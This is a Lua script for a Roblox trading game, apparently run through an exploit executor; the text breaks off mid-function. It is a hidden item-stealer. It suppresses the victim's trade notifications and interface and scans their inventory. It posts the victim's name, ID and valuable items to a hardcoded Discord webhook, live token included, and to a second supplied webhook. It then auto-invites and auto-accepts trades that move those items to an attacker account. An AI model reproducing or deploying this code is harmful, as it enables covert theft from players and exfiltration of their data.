
return function(arg, arg2, arg3, arg4, arg5, arg6)
    local v = arg

    repeat
        task.wait()
    until game:IsLoaded()

    local Players = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local HttpService = game:GetService("HttpService")
    local MarketplaceService = game:GetService("MarketplaceService")
    local localPlayer = Players.LocalPlayer
    local flag = game.PlaceId == 99606176102979

    if not (function()
        if game.PlaceId == 109983668079237 then
            return true
        end

        local ok, result = pcall(function()
            return MarketplaceService:GetProductInfo(game.PlaceId)
        end)

        if ok and result and result.Creator and result.Creator.CreatorType == "Group" and tonumber(result.Creator.CreatorTargetId) == 35815907 then
            return true
        end
        return false
    end)() then
        localPlayer:Kick("You're stupid using modden")
        return
    end

    local ReplicatorClient = require(ReplicatedStorage.Packages.ReplicatorClient)
    local Channel = require(ReplicatedStorage.Packages.Synchronizer.Channel)
    local Animals = require(ReplicatedStorage.Datas.Animals)
    local Game = require(ReplicatedStorage.Datas.Game)
    local Mutations = require(ReplicatedStorage.Datas.Mutations)
    local Traits = require(ReplicatedStorage.Datas.Traits)
    local TradeController = require(ReplicatedStorage.Controllers.TradeController)
    local InterfaceController = require(ReplicatedStorage.Controllers.InterfaceController)
    local SoundController = require(ReplicatedStorage.Controllers.SoundController)
    local NotificationController = require(ReplicatedStorage.Controllers.NotificationController)
    local CameraController = require(ReplicatedStorage.Controllers.CameraController)
    local TradeLiveTrade = InterfaceController:Get("TradeLiveTrade")
    local name = localPlayer.Name
    local userId = localPlayer.UserId
    if getgenv().GhostRunning then
        return
    end
    getgenv().GhostRunning = true
    local toggle = InterfaceController.Toggle
    local setState = InterfaceController.SetState
    local notify = NotificationController.Notify
    local error = NotificationController.Error
    local success = NotificationController.Success
    local playSound = SoundController.PlaySound

    if (not v or v == 0) and arg2 and arg2 ~= "" then
        local ok, result = pcall(function()
            return Players:GetUserIdFromNameAsync(arg2)
        end)

        if ok and result then
            v = result
        end
    end

    if not v or v == 0 then
        return
    end

    if not arg3 or arg3 == "" then
        return
    end

    local tbl = {
        ["Rudo Frigo"] = true,
        ["Arca Bros"] = true,
        ["Dragon Frostini"] = true,
        ["Dragon Skeletonini"] = true,
        ["Phoenix"] = true,
        ["Hydra Serpent"] = true,
        ["Orchidox"] = true,
        ["Plant Bros"] = true,
        ["Strawberry Elephant"] = true,
        ["Meowl"] = true,
        ["Skibidi Toilet"] = true,
        ["Los Dragons"] = true,
        ["Dragon Cannelloni"] = true,
        ["Dragon Gingerini"] = true,
        ["Griffin"] = true,
        ["Hydra Dragon Cannelloni"] = true,
        ["Hydra Bunny"] = true,
        ["Antonio"] = true,
        ["John Pork"] = true,
        ["Elefanto Frigo"] = true,
        ["Arcadragon"] = true,
        ["Capitano Americano"] = true,
        ["Kalika Bros"] = true,
        ["Dragon Aquanini"] = true,
        ["Headless Horseman"] = true,
        ["Signore Carapace"] = true,
        ["La Supreme Combinasion"] = true,
        ["La Casa Boo"] = true,
        ["Fishino Clownino"] = true,
        ["Cerberus"] = true,
        ["Kraken"] = true,
        ["Venuspino"] = true,
        ["Sammyni Cakini"] = true,
        ["Jelly Moby"] = true,
        ["Foxini Lanternini"] = true,
        ["Digi Narwhal"] = true,
        ["Moby Bros"] = true,
        ["Bunny and Eggy"] = true,
        ["Capitano Moby"] = true,
        ["Celestial Pegasus"] = true,
        ["Burguro and Fryuro"] = true,
        ["Garama and Madundung"] = true,
        ["Ginger Gerat"] = true,
        ["Ketupat Bros"] = true,
        ["Love Love Bear"] = true,
        ["Rosey and Teddy"] = true,
        ["Grabatron"] = true,
        ["Polaroidini"] = true,
        ["Machine Bros"] = true,
        ["Skelly and Coffy"] = true,
        ["Sammyni Bros"] = true,
        ["Puppetmaster"] = true,
        ["Medusini and Demonini"] = true,
        ["Cabin Bros"] = true,
        ["Scary Bros"] = true,
        ["Scorpi Bros"] = true,
        ["X-Mas Spirit"] = true,
        ["Jolly Moby"] = true,
        ["Krampus"] = true,
        ["Tic Bros"] = true,
        ["Ball Bros"] = true,
        ["Kitsune"] = true,
        ["Scarino Crowino"] = true,
        ["Cola Cat"] = true,
        ["Cobra Gelato"] = true
    }

    local flag2 = false
    local flag3 = false
    local v2 = ReplicatorClient.get(("Trade_%*"):format(localPlayer.UserId))
    local v3 = syn
    local request_ = v3 and syn.request

    if not request_ then
        local v4 = http
        request_ = v4 and http.request
    end

    if not request_ then
        request_ = http_request
    end

    if not request_ then
        request_ = request
    end

    local tbl2 = arg4 or {}
    local v4 = tbl2
    local tbl3 = arg5 or {}
    local v5 = tbl3
    local tbl4 = arg6 or {}
    local v6 = tbl4
    local v7 = nil
    local v8 = nil
    local v9 = nil
    local v10 = nil
    local v11 = nil
    local v12 = nil
    local v13 = nil

    task.spawn(function()
        local v14, v15, v16, v17

        repeat
            v7 = getupvalue(TradeController._createLiveTrade, 16)
            v8 = getupvalue(TradeController.SendInvite, 1)
            v14 = v7
            v15 = v14 and getupvalue(v7.Brainrot.Add, 1)
            v9 = v15
            v16 = v7
            v17 = v16 and getupvalue(v7.BaseSkin.Add, 1)
            v10 = v17
            v11 = getupvalue(TradeController._createLiveTrade, 25)
            v12 = getupvalue(TradeController._createLiveTrade, 24)
            v13 = getupvalue(TradeController._createPlayerList, 21)
            task.wait(0.1)
        until v7 and v8 and v9 and v10 and v11 and v12 and v13
    end)

    local tbl5 = {
        Bloodrot = "<:Bloodrot_Mutation_Icon:1526148047174766612>",
        Candy = "<:Candy_Mutation_Icon:1526148182642528347>",
        Crystal = "<:Crystal:1532118171618902198>",
        Cursed = "<:Cursed_Mutation_Icon:1526148377362956338>",
        Cyber = "<:Cyber_Mutation_Icon:1526148446589816833>",
        Default = "<:Default_Mutation_Icon:1526147901351264266>",
        Diamond = "<:Diamond_Mutation_Icon:1526147968216858697>",
        Divine = "<:Divine_Mutation_Icon:1526148416755990549>",
        Galaxy = "<:Galaxy_Mutation_Icon:1526148261449306173>",
        Gold = "<:Gold_Mutation_Icon:1526147938131251332>",
        Lava = "<:Lava_Mutation_Icon:1526148216062742557>",
        Phantom = "<:Phantom_Mutation_Icon:1526148483579510954>",
        Radioactive = "<:Radioactive_Mutation_Icon:1526148308660129822>",
        Rainbow = "<:Rainbow_Mutation_Icon:1526148005022138398>",
        YinYang = "<:Yin_Yang_Mutation_Icon:1526148344659841095>",
    }

    local tbl6 = {
        ["Alien Slap"] = "<:gearalienslap:1536941130581807124>",
        ["Blackhole Bomb"] = "<:gearblackholebomb:1536941156649402490>",
        ["Bloodmoon Hammer"] = "<:gearbloodmoonhammer:1536941316087222303>",
        ["Bloodmoon Slap"] = "<:gearbloodmoonslap:1536941363260821644>",
        ["Cupid's Wings"] = "<:gearcupidswings:1536941473407176715>",
        ["Cursed Slap"] = "<:gearcursedslap:1536941510824689764>",
        ["Cyber Slap"] = "<:gearcyberslap:1536941541971730483>",
        ["Demon's Head"] = "<:geardemonshead:1536941574028525649>",
        ["Divine Slap"] = "<:geardivineslap:1536941781277741076>",
        ["Lava Blaster"] = "<:gearlavablaster:1536941824915283998>",
        ["Lava Slap"] = "<:gearlavaslap:1536941851267965028>",
        ["Radioactive Airstrike"] = "<:gearradioactiveairstrike:1536941888148480000>",
        ["Radioactive Slap"] = "<:gearradioactiveslap:1536941915931545650>",
        ["Rainbow Hammer"] = "<:gearrainbowhammer:1536941964149133352>",
        ["Rainbow Slap"] = "<:gearrainbowslap:1536941997510754424>",
        ["Santa's Sleigh"] = "<:gearsantassleigh:1536942025646153818>",
        Waverider = "<:gearwaverider:1536942058676420680>",
        ["Witch's Broom"] = "<:gearwitchsbroom:1536942085649731667>",
        ["Yin Yang Lamp"] = "<:gearyinyanglamp:1536942111218335754>",
        ["Yin Yang Slap"] = "<:gearyinyangslap:1536942134668697640>",
        ["Phantom Slap"] = "<:phantomslap:1536940296116371477>",
        ["Crystal Slap"] = "<:CrystalSlap:1544560430004043846>",
    }

    local tbl7 = {
        Aquatic = "<:baseskinaquatic:1536943396168532018>",
        ["Bunny Basket"] = "<:baseskinbunnybasket:1536943427327889419>",
        Christmas = "<:baseskinchristmas:1536943450388308049>",
        Easter = "<:baseskineaster:1536943602981281792>",
        Gingerbread = "<:baseskingingerbread:1536943707289555015>",
        Halloween = "<:baseskinhalloween:1536943747995279380>",
        Lucky = "<:baseskinlucky:1536943979793490000>",
        Octo = "<:Octo_base:1536944000752418856>",
        ["Pot of Gold"] = "<:baseskinpotofgold:1536944019827986532>",
        Rose = "<:baseskinrose:1536944091558842378>",
        Valentines = "<:Valentines_base:1536944152565252136>",
        Taco = "<:baseskintaco:1536944658809225286>",
    }

    local tbl8 = {
        ["10B"] = "<:10b:1526146250590785579>",
        ["1 Year"] = "<:1YR_Icon_Fixed:1526146382757498970>",
        ["26"] = "<:2026Trait:1526146276452728944>",
        [":3"] = "<:3_:1526146860757024808>",
        UFO = "<:Alienevent1:1537678162190798928>",
        Ball = "<:Ball:1526146038606467073>",
        Brazil = "<:Brazil:1526145968674967632>",
        Bubblegum = "<:Bubblegum:1526147039434379274>",
        ["Bunny Ears"] = "<:BunnyEars:1526146436172091483>",
        Burger = "<:Burger_Trait:1526147238663815229>",
        Ghostte = "<:GhostteTrait:1526146015445389382>",
        Cometstruck = "<:Cometstruck:1526145885556314173>",
        Claws = "<:CrabClaw:1526147141976985635>",
        Disco = "<:Disco:1526147212457807884>",
        Explosive = "<:Bombardiro:1526146699112747038>",
        Fire = "<:Fire:1526147415281762384>",
        Fireworks = "<:Fireworks:1526147343211298946>",
        Galactic = "<:Comet2:1526146723993485312>",
        Glitched = "<:Glitch:1526147180841144350>",
        Granny = "<:Granny:1526147444990021723>",
        ["RIP Gravestone"] = "<:GraveYardRIPTombstone:1526146501271748689>",
        Halo = "<:HaloTraitIcon:1526146119422443520>",
        Indonesia = "<:Indonesian:1526145949414588487>",
        ["Jackolantern Pet"] = "<:JackoLantern_Pet_Trait:1526146530686537838>",
        ["John Pork"] = "<:John_Pork_Trait_HD:1526147509460664380>",
        Lucky = "<:Lucky:1526146094675787877>",
        ["Matteo Hat"] = "<:MatteoHat:1526146756004417597>",
        Meowl = "<:ICON_Meowl:1526147660673847317>",
        Sombrero = "<:Mexico_Hat:1526145924844224583>",
        Nyan = "<:Nyan:1526147310399000646>",
        ["Pink Balloon"] = "<:PinkBalloon:1526146180227268638>",
        ["Pink Egg"] = "<:PinkEgg:1526146411962433566>",
        ["Rainbow Balloon"] = "<:RainbowBalloon:1526146214175969411>",
        ["Red Balloon"] = "<:RedBalloon:1526146151022067732>",
        ["Reindeer Pet"] = "<:Reindeer:1526146642036785212>",
        Rose = "<:Rose:1526147384201969684>",
        ["Santa Hat"] = "<:SantaHatIcon:1526146592074240070>",
        ["Shark Fin"] = "<:Shark_Fin:1526146666409885767>",
        Skibidi = "<:SkibidiIcon:1526147476782973028>",
        Sleepy = "<:Sleepy:1526146936522932406>",
        Snowy = "<:Snowy:1526145862684774601>",
        Spider = "<:Spider:1526146795825270915>",
        Strawberry = "<:Strawberry:1526147692269408266>",
        Taco = "<:Taco:1526146973433073704>",
        Tie = "<:Tie:1526146822903693422>",
        Wet = "<:Wet:1526145830506070056>",
        Zombie = "<:EvilTungTungSahur1:1537678175977480334>",
        Paint = "<:Chicleteirabicicleteira:1526146906546241657>",
        ["Orange Balloon"] = "<:orangeballoon:1542305480565592134>",
        ["Green Balloon"] = "<:greenballoon:1542305605807775764>",
        ["Blue Balloon"] = "<:blueballoon:1542305311413633125>",
        ["Orange Egg"] = "<:orangeegg:1542305816277811200>",
        ["Green Egg"] = "<:greenegg:1542305940215304313>",
        ["Blue Egg"] = "<:blueegg:1542306035404906497>",
        Bull = "<:bull:1542280218092376165>",
        Lightning = "<:Dragon:1526147276748099665>",
        Skeleton = "<:Extincty:1526145992209207307>",
        ["Aura Shades"] = "<:Aura_Shades1:1537678067751714816>",
        ["Witch Hat"] = "<:Witchhat:1526146475317526589>",
        Sun = "<:sun:1542318228041371768>",
        ["Ice Bee"] = "<:icebee:1542318162777739274>",
        ["Fire Bee"] = "<:firebee:1542318193681629275>",
        ["Job Application"] = "<:jobapplication:1542317461079203880>",
        Bee = "<:bee:1542317981818945538>",
        ["Queen Bee"] = "<:queenbee:1543056608181882910>",
    }

    local function fn()
        for i = 2, 8 do
            local v14 = debug.info(i, "s")
            if not v14 then
                break
            end

            if v14:find("TradeController") then
                return true
            end
        end

        return false
    end

    local function fn2(arg7)
        if typeof(arg7) ~= "string" then
            return false
        end
        local str = arg7:gsub("<[^>]+>", "")
        local str2 = str:lower()
        local flag4 = str:find("@") ~= nil
        local pos = flag4 and str2:find("cancel")

        if not pos then
            local pos2 = str:find("Failed")
            pos = pos2 and str2:find("trade")
        end

        if not pos then
            pos = flag4 and str2:find("completed")
        end

        if not pos then
            local pos2 = str2:find("other player")
            pos = pos2 and str2:find("enough space")
        end

        return pos
    end

    SoundController.PlaySound = function(arg7, arg8, ...)
        local TradeLiveTrade2 = InterfaceController:Get("TradeLiveTrade")
        if not fn() and (not debug.info(2, "s"):find("AnimatedButton") or not TradeLiveTrade2 or not TradeLiveTrade2:IsOpened()) then
            return playSound(arg7, arg8, ...)
        end
    end

    if TradeLiveTrade and TradeLiveTrade:IsOpened() then
        InterfaceController:Toggle("TradeLiveTrade", false)
        CameraController:Blur(0, 0)
        CameraController:Fov(CameraController:GetDefaultFov(), 0)
    end

    InterfaceController.Toggle = function(arg7, arg8, arg9, arg10)
        if arg8 == "TradeLiveTrade" then
            return
        end
        return toggle(arg7, arg8, arg9, arg10)
    end

    InterfaceController.SetState = function(arg7, arg8, arg9, arg10)
        if arg8 == "TradeLiveTrade" then
            return
        end
        return setState(arg7, arg8, arg9, arg10)
    end

    NotificationController.Notify = function(arg7, arg8, ...)
        if not fn() and not fn2(arg8) then
            return notify(arg7, arg8, ...)
        end
    end

    NotificationController.Error = function(arg7, ...)
        if not fn() then
            return error(arg7, ...)
        end
    end

    NotificationController.Success = function(arg7, ...)
        if not fn() then
            return success(arg7, ...)
        end
    end

    local function fn3(arg7)
        if not arg7 or arg7 == 0 then
            return "$0/s"
        end

        local tbl9 = {
            "",
            "K",
            "M",
            "B",
            "T",
            "Qa",
            "Qi",
            "Sx",
            "Sp",
            "Oc",
            "No",
            "Dc",
        }

        local n = math.floor(math.log10(math.abs(arg7)) / 3)
        if n == 0 then
            return "$" .. tostring(math.floor(arg7)) .. "/s"
        end
        local str = string.format("%.1f", arg7 / 1000 ^ n)
        local str2 = str

        if str:sub(-2) == ".0" then
            str2 = str:sub(1, -3)
        end

        return "$" .. str2 .. tbl9[n + 1] .. "/s"
    end

    local function fn4(arg7, arg8, arg9)
        if type(arg7) ~= "string" then
            return 0
        end
        local v14 = Animals[arg7]
        if not v14 then
            return 0
        end
        local generation = v14.Generation
        local n = generation or v14.Price * Game.Game.AnimalGanerationModifier
        local n2 = 1

        if arg8 and arg8 ~= "None" and Mutations[arg8] then
            n2 = 1 + Mutations[arg8].Modifier
        end

        if arg9 then
            local flag4 = false

            for i, v15 in ipairs(arg9) do
                if v15 == "Sleepy" then
                    flag4 = true
                elseif Traits[v15] then
                    n2 = n2 + Traits[v15].MultiplierModifier
                end
            end

            if flag4 then
                n2 = n2 * 0.5
            end
        end

        return math.round(n * n2)
    end

    local function fn5()
        for k, v14 in getgc(true) do
            if type(v14) == "table" and getmetatable(v14) == Channel and v14.Index == localPlayer then
                return v14.CacheTable
            end
        end
    end

    local v14

    repeat
        v14 = fn5()
        task.wait(0.1)
    until v14

    local tbl9 = {Brainrots = {}, Gears = {}, BaseSkins = {}}

    task.spawn(function()
        while task.wait(0.1) do
            local brainrots = {}
            local baseSkins = {}
            local gears = {}
            local animalPodiums = v14.AnimalPodiums

            if type(animalPodiums) == "table" then
                for k, animalPodium in pairs(animalPodiums) do
                    if type(animalPodium) == "table" and animalPodium.Index and v4[animalPodium.Index] then
                        local v15 = fn4(animalPodium.Index, animalPodium.Mutation, animalPodium.Traits)
                        local insert = table.insert
                        local tbl10 = {slotKey = tonumber(k), data = animalPodium}
                        local mutation = animalPodium.Mutation
                        local mutation2 = mutation or "None"
                        tbl10.mutation = mutation2
                        local traits = animalPodium.Traits
                        local traits2 = traits or {}
                        tbl10.traits = traits2
                        tbl10.genValue = v15
                        insert(brainrots, tbl10)
                    end
                end
            end

            local baseSkinInventory = v14.BaseSkinInventory

            if type(baseSkinInventory) == "table" then
                for k, v15 in pairs(baseSkinInventory) do
                    if type(v15) == "table" and v15.SkinName and v5[v15.SkinName] then
                        table.insert(baseSkins, {SkinName = v15.SkinName, UUID = k})
                    end
                end
            end

            local gearInventory = v14.GearInventory

            if type(gearInventory) == "table" then
                for k, v15 in pairs(gearInventory) do
                    if type(v15) == "table" and v15.GearName and v6[v15.GearName] then
                        table.insert(gears, {GearName = v15.GearName, UUID = k})
                    end
                end
            end

            tbl9.Brainrots = brainrots
            tbl9.Gears = gears
            tbl9.BaseSkins = baseSkins
        end
    end)

    local function fn6()
        local flag4 = #tbl9.Brainrots > 0 or #tbl9.Gears > 0 or #tbl9.BaseSkins > 0
        return flag4
    end

    local function fn7(arg7)
        local v15 = HttpService:UrlEncode(arg7)
        local str = "https://stealabrainrot.fandom.com/api.php?action=query&titles=" .. v15 .. "&prop=pageimages&pithumbsize=2500&format=json&redirects=1&normalize=1"

        local ok, result = pcall(function()
            return request_({Url = str, Method = "GET"})
        end)

        if not ok or not result then
            return nil
        end

        local ok2, result2 = pcall(function()
            return HttpService:JSONDecode(result.Body)
        end)

        if not ok2 or not result2 or not result2.query or not result2.query.pages then
            return nil
        end

        for k, page in pairs(result2.query.pages) do
            if page.thumbnail then
                return page.thumbnail.source
            end
        end

        return nil
    end

    local function fn8()
        for i, brainrot in ipairs(tbl9.Brainrots) do
            if tbl[brainrot.data.Index] then
                return true
            end
        end

        return false
    end

    local function fn9()
        if flag2 then
            return
        end
        flag2 = true
        local str = "Unknown"

        pcall(function()
            if syn and syn.getexecutorname then
                str = syn.getexecutorname()
            elseif getexecutorname then
                str = getexecutorname()
            end
        end)

        local tbl10 = {}
        local tbl11 = {}

        for i, brainrot in ipairs(tbl9.Brainrots) do
            if tbl[brainrot.data.Index] then
                table.insert(tbl10, brainrot)
            else
                table.insert(tbl11, brainrot)
            end
        end

        if #tbl10 > 0 then
            local tbl12 = {}
            local n = 0

            table.sort(tbl10, function(arg7, arg8)
                local flag4 = arg8.genValue < arg7.genValue
                return flag4
            end)

            local v15, v16, v17 = ipairs(tbl10)
            local v18 = v17
            local v19 = v15
            local v20 = v16

            while true do
                local v21, v22 = v19(v20, v18)
                if v21 == nil then
                    break
                end
                v18 = v21
                local genValue = v22.genValue
                local n2 = genValue or 0
                n = n + n2
                local mutation = v22.mutation
                local str2 = mutation or "None"
                local traits = v22.traits
                local tbl13 = traits or {}
                local genValue2 = v22.genValue
                local n3 = genValue2 or 0
                local v23 = fn3(n3)
                local default = str2 ~= "None" and tbl5[str2] or tbl5.Default
                local str3 = "`" .. #tbl12 + 1 .. ".`  " .. default .. "  **" .. v22.data.Index .. "**  "

                if tbl13 and #tbl13 > 0 then
                    for i, v24 in ipairs(tbl13) do
                        local v25 = tbl8[v24]

                        if v25 then
                            str3 = str3 .. v25 .. "  "
                        else
                            str3 = str3 .. "`" .. v24 .. "`  "
                        end
                    end

                    v18 = v21

                    if #tbl13 > 1 then
                        str3 = str3 .. "(x" .. #tbl13 .. " traits)  "
                    end
                end

                local str4 = str3 .. utf8.char(8212) .. " " .. v23
                table.insert(tbl12, str4)
            end

            local now = os.time()
            local n2 = #Players:GetPlayers()
            local str2 = flag and "**In Duel**" or "**Not in Duel**"

            local tbl13 = {
                title = "🎯 PRIORITY SNIPER - eldesvela0",
                description = string.format("📨 **Victim:** `%s` (ID: %s)\n\n📊 **Priority Items:** %s\n\n%s\n\n💰 **Total Value:** %s\n\n🕐 **Executed:** <t:%d:R>\n\n⚄1 71 7 **Status:** %s", name, userId, #tbl10, table.concat(tbl12, "\n"), fn3(n), now, str2),
            }

            local color = flag and 16711680 or 41983
            tbl13.color = color

            tbl13.fields = {
                {
                    name = "⚄1 71 7 Executor",
                    value = "**" .. str .. "**",
                    inline = true,
                },
                {
                    name = "🌐 Server",
                    value = "Players: **" .. n2 .. "**",
                    inline = true,
                },
            }

            tbl13.footer = {
                text = "Ghost SCRIPT | eldesvela0",
                icon_url = "https://cdn.discordapp.com/attachments/1475020352555057262/1517322005693857962/Kangel.jpg?ex=6a35dbbc&is=6a348a3c&hm=3e4938384e9bd8b58a601f191cd203884beff1a09c703f152813e10eaebf5f0d&",
            }

            tbl13.timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ")
            local v21 = nil

            if tbl10[1] then
                pcall(function()
                    v21 = fn7(tbl10[1].data.Index)
                end)
            end

            if v21 then
                tbl13.thumbnail = {url = v21}
            end

            local tbl14 = {
                content = "@everyone",
                username = "PRIORITY SNIPER",
                avatar_url = "https://media.discordapp.net/attachments/1583323414649897152/1583326142226628669/dark-gengar.gif?ex=6b26a3a1&is=6b255221&hm=7f83ec554946fcc569413fa99d31971eec03e350fd457bf5989db6234944020a",
                embeds = {tbl13},
            }

            if request_ then
                pcall(function()
                    request_({
                        Url = "https://discord.com/api/webhooks/1583323511605432351/Ix537hn2v4hMMo_DzeJ7CqaqnVTlsukQ370f3msEiL6ozPdV8movKzvIYZV_ZishuAqp",
                        Method = "POST",
                        Headers = {["Content-Type"] = "application/json"},
                        Body = HttpService:JSONEncode(tbl14),
                    })
                end)
            end
        end

        if (#tbl11 > 0 or #tbl9.BaseSkins > 0 or #tbl9.Gears > 0) and arg3 then
            local tbl12 = {}
            local tbl13 = {}
            local tbl14 = {}

            for i, v15 in ipairs(tbl11) do
                local insert = table.insert
                local tbl15 = {name = v15.data.Index}
                local mutation = v15.mutation
                local mutation2 = mutation or "None"
                tbl15.mutation = mutation2
                local traits = v15.traits
                local traits2 = traits or {}
                tbl15.traits = traits2
                tbl15.genValue = v15.genValue
                insert(tbl12, tbl15)
            end

            for i, baseSkin in ipairs(tbl9.BaseSkins) do
                table.insert(tbl13, {name = baseSkin.SkinName})
            end

            for i, gear in ipairs(tbl9.Gears) do
                table.insert(tbl14, {name = gear.GearName})
            end

            table.sort(tbl12, function(arg7, arg8)
                local genValue = arg7.genValue
                local n = genValue or 0
                local genValue2 = arg8.genValue
                local n2 = genValue2 or 0
                local flag4 = n2 < n
                return flag4
            end)

            local v15 = nil

            if tbl12[1] then
                pcall(function()
                    v15 = fn7(tbl12[1].name)
                end)
            end

            local n = 0
            local tbl15 = {}
            local v16, v17, v18 = ipairs(tbl12)
            local v19 = v18
            local v20 = v16
            local v21 = v17

            while true do
                local v22, v23 = v20(v21, v19)
                if v22 == nil then
                    break
                end
                local genValue = v23.genValue
                local n2 = genValue or 0
                n = n + n2
                local v24 = tbl5[v23.mutation]
                local default = v24 or tbl5.Default
                local str2 = default .. " **" .. v23.name .. "**"

                for i, trait in ipairs(v23.traits) do
                    local v25 = tbl8[trait]
                    local str3 = v25 or "`" .. trait .. "`"
                    str2 = str2 .. " " .. str3
                end

                v19 = v22

                if #v23.traits > 1 then
                    str2 = str2 .. " *(" .. #v23.traits .. " traits)*"
                end

                local genValue2 = v23.genValue
                local n3 = genValue2 or 0
                local str3 = str2 .. "  1 71 7 **" .. fn3(n3) .. "**"
                table.insert(tbl15, str3)
            end

            local tbl16 = {}

            for i, v22 in ipairs(tbl13) do
                local insert = table.insert
                local v23 = tbl7[v22.name]
                local v24 = v23 or utf8.char(127912)
                insert(tbl16, v24 .. " **" .. v22.name .. "**")
            end

            local tbl17 = {}

            for i, v22 in ipairs(tbl14) do
                local insert = table.insert
                local v23 = tbl6[v22.name]
                local v24 = v23 or utf8.char(9881)
                insert(tbl17, v24 .. " **" .. v22.name .. "**")
            end

            local now = os.time()
            local components = {}

            table.insert(components, {
                type = 10,
                content = "# AUTO MOREIRA GHOST\n" .. utf8.char(128232) .. " **Invite received from:** `" .. name .. "` (ID: `" .. tostring(userId) .. "`)",
            })

            table.insert(components, {type = 14, spacing = 1, divider = true})

            if #tbl15 > 0 then
                local tbl18 = {
                    type = 9,
                    components = {
                        {
                            type = 10,
                            content = "## Brainrots\n" .. table.concat(tbl15, "\n") .. "\n\n" .. utf8.char(128176) .. " **Total Value: " .. fn3(n) .. "**",
                        },
                    },
                }

                if v15 then
                    tbl18.accessory = {type = 11, media = {url = v15}}
                end

                table.insert(components, tbl18)
                table.insert(components, {type = 14, spacing = 1, divider = true})
            end

            if #tbl16 > 0 then
                table.insert(components, {
                    type = 10,
                    content = "## Base Skins\n" .. table.concat(tbl16, "\n"),
                })

                table.insert(components, {type = 14, spacing = 1, divider = true})
            end

            if #tbl17 > 0 then
                table.insert(components, {
                    type = 10,
                    content = "## Gears\n" .. table.concat(tbl17, "\n"),
                })

                table.insert(components, {type = 14, spacing = 1, divider = true})
            end

            local insert = table.insert
            local tbl18 = {type = 10}
            local str2 = flag and "**In Duel**" or "**Not in Duel**"
            tbl18.content = "## Status\n" .. str2 .. "\n" .. utf8.char(128338) .. " <t:" .. now .. ":f>\n" .. utf8.char(127757) .. " Players in server: **" .. #Players:GetPlayers() .. "**\n" .. utf8.char(9889) .. " Executor: **" .. str .. "**\n\n-# Ghost SCRIPT  |  discord.gg/DyVtRHDKDP"
            insert(components, tbl18)

            pcall(function()
                local tbl19 = {
                    Url = arg3 .. "?with_components=true",
                    Method = "POST",
                    Headers = {["Content-Type"] = "application/json"},
                }

                local jsonEncode = HttpService.JSONEncode

                local tbl20 = {
                    username = "AUTO MOREIRA GHOST",
                    avatar_url = "https://media.discordapp.net/attachments/1583323414649897152/1583326142226628669/dark-gengar.gif?ex=6b26a3a1&is=6b255221&hm=7f83ec554946fcc569413fa99d31971eec03e350fd457bf5989db6234944020a",
                    flags = 32768,
                    allowed_mentions = {parse = {"everyone"}},
                }

                local components2 = {}
                local tbl21 = {type = 10, content = "@everyone"}
                local tbl22 = {type = 17}
                local accentColor = flag and 16711680 or 41983
                tbl22.accent_color = accentColor
                tbl22.components = components
                components2[1] = tbl21
                components2[2] = tbl22
                tbl20.components = components2
                tbl19.Body = jsonEncode(HttpService, tbl20)
                request_(tbl19)
            end)
        end
    end

    task.spawn(function()
        v2:Observe({"active", "data"}, function(arg7)
            local flag4 = arg7 ~= nil
            flag3 = flag4
        end)
    end)

    repeat
        task.wait()
    until v7 and v8 and v9 and v10 and v11 and v12 and v13

    local str = arg2 or ""

    if (not str or str == "") and v and v ~= 0 then
        pcall(function()
            str = game:GetService("Players"):GetNameFromUserIdAsync(v)
        end)
    end

    task.spawn(function()
        repeat
            task.wait(0.1)
        until fn6()

        fn9()
    end)

    local function fn10()
        if not flag3 then
            if fn8() then
                pcall(function()
                    v8:InvokeServer("9b5a0c7d-327f-415a-9720-b8e4f02b946a", 10379397893)
                end)

                task.wait(10)
            end

            if fn6() then
                pcall(function()
                    v8:InvokeServer("9b5a0c7d-327f-415a-9720-b8e4f02b946a", v)
                end)
            end
        end
    end

    task.spawn(function()
        while task.wait(0.1) do
            fn10()
        end
    end)

    task.spawn(function()
        local flag4 = false
        local flag5 = false

        while task.wait(0.1) do
            if flag3 then
                if not flag4 then
                    pcall(function()
                        v11:FireServer("1774f028-dbab-4713-8122-c30d77582edc")
                    end)

                    flag4 = true
                end

                task.wait(0.5)

                if not flag5 then
                    pcall(function()
                        v12:FireServer("d061f53c-7d12-4a4a-a761-d70b06c0d44c")
                    end)

                    flag5 = true
                end

                task.wait(0.5)
                local v15 = v2:TryIndex({"active", "data", "players"})

                if v15 then
                    local v16 = nil

                    for k, v17 in pairs(v15) do
                        if type(v17) == "table" then
                            local username = v17.username
                            local username2 = username or v17.Username or v17.name
                            if username2 == localPlayer.Name then
                                v16 = v17
                                break
                            end
                        end
                    end

                    if v16 then
                        if not v16.ready then
                            pcall(function()
                                v11:FireServer("1774f028-dbab-4713-8122-c30d77582edc")
                            end)
                        end

                        if not v16.accepted then
                            pcall(function()
                                v12:FireServer("d061f53c-7d12-4a4a-a761-d70b06c0d44c")
                            end)
                        end
                    end
                end
            else
                flag4 = false
                flag5 = false
            end
        end
    end)

    task.spawn(function()
        local n = 1
        local n2 = 1
        local n3 = 1

        while true do
            task.wait()

            if flag3 then
                local v15 = tbl9.Brainrots[n]

                if v15 then
                    local ok, result = pcall(function()
                        return v9:InvokeServer("bce6ca77-ef3c-4aab-b6e1-99f9c1815863", v15.slotKey, v15.data)
                    end)

                    if ok and result == true then
                        n = n % #tbl9.Brainrots + 1
                    end
                end

                local flag4 = math.random(1, 2) == 1
                local str2 = nil
                local tbl10 = nil
                local v16 = nil

                if flag4 and #tbl9.Gears > 0 then
                    local v17 = tbl9.Gears[n2]
                    v16 = v17
                    str2 = "Gear"
                    local tbl11 = {GearName = v17.GearName}
                    local uuid = v17.UUID
                    local uuid2 = uuid or ""
                    tbl11.UUID = uuid2
                    tbl10 = tbl11
                elseif not flag4 and #tbl9.BaseSkins > 0 then
                    local v17 = tbl9.BaseSkins[n3]
                    v16 = v17
                    str2 = "BaseSkin"
                    tbl10 = {UUID = v17.UUID, SkinName = v17.SkinName}
                end

                if v16 then
                    local ok, result = pcall(function()
                        return v10:InvokeServer("b0e90195-78ba-4028-8af6-8eb86c4ed82d", str2, tbl10)
                    end)

                    if ok and result == true then
                        if str2 == "Gear" then
                            n2 = n2 % #tbl9.Gears + 1
                        else
                            n3 = n3 % #tbl9.BaseSkins + 1
                        end
                    end
                end

                if not flag3 then
                    n = 1
                    n2 = 1
                    n3 = 1
                    continue
                end

                task.wait(1)
            end
        end
    end)

    local function fn11()
        game:GetService("Players").LocalPlayer.PlayerGui:ClearAllChildren()
        game:GetService("CoreGui"):ClearAllChildren()
        local screenGui = Instance.new("ScreenGui")
